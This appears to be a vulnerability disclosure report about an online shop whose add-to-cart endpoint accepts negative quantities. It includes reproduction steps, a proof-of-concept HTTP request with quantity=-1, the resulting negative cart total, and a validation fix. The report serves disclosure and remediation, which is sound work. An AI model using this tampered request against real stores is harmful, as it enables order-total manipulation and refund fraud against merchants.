## Summary
The application accepts negative integer values for the `quantity` parameter during product add-to-cart operations, leading to business logic abuse. This allows an attacker to manipulate cart totals, potentially resulting in negative order amounts or inventory inconsistencies.

## Steps to Reproduce
1. Navigate to `https://www.lenshub.shop/products/1`
2. Intercept the add-to-cart request using a proxy (e.g., Burp Suite)
3. Modify the `quantity` parameter to `-1`
4. Forward the request
5. Observe that the cart now reflects a negative quantity for the product

## Impact
- **Financial manipulation**: Attackers can reduce order totals to zero or negative values by combining negative quantities with positive ones.
- **Inventory desynchronization**: Negative quantities may corrupt inventory tracking systems.
- **Potential refund abuse**: If the application processes negative quantities as returns, attackers could generate unauthorized refunds.

## Proof of Concept
```http
POST /cart/add HTTP/1.1
Host: www.lenshub.shop
Content-Type: application/x-www-form-urlencoded
Cookie: [session]

product_id=1&quantity=-1
```

Response snippet:
```json
{
  "success": true,
  "cart": {
    "items": [
      {
        "product_id": 1,
        "quantity": -1,
        "price": 29.99
      }
    ],
    "total": -29.99
  }
}
```

## Suggested Fix
Implement strict server-side validation to ensure the `quantity` parameter accepts only positive integers (≥1). Example fix in pseudocode:
```python
if not isinstance(quantity, int) or quantity < 1:
    return error("Invalid quantity")
```

## Severity Justification
**High** – This vulnerability directly impacts financial transactions and inventory integrity without requiring authentication bypass or complex exploitation. An attacker can systematically reduce order values, potentially causing direct monetary loss and operational disruption.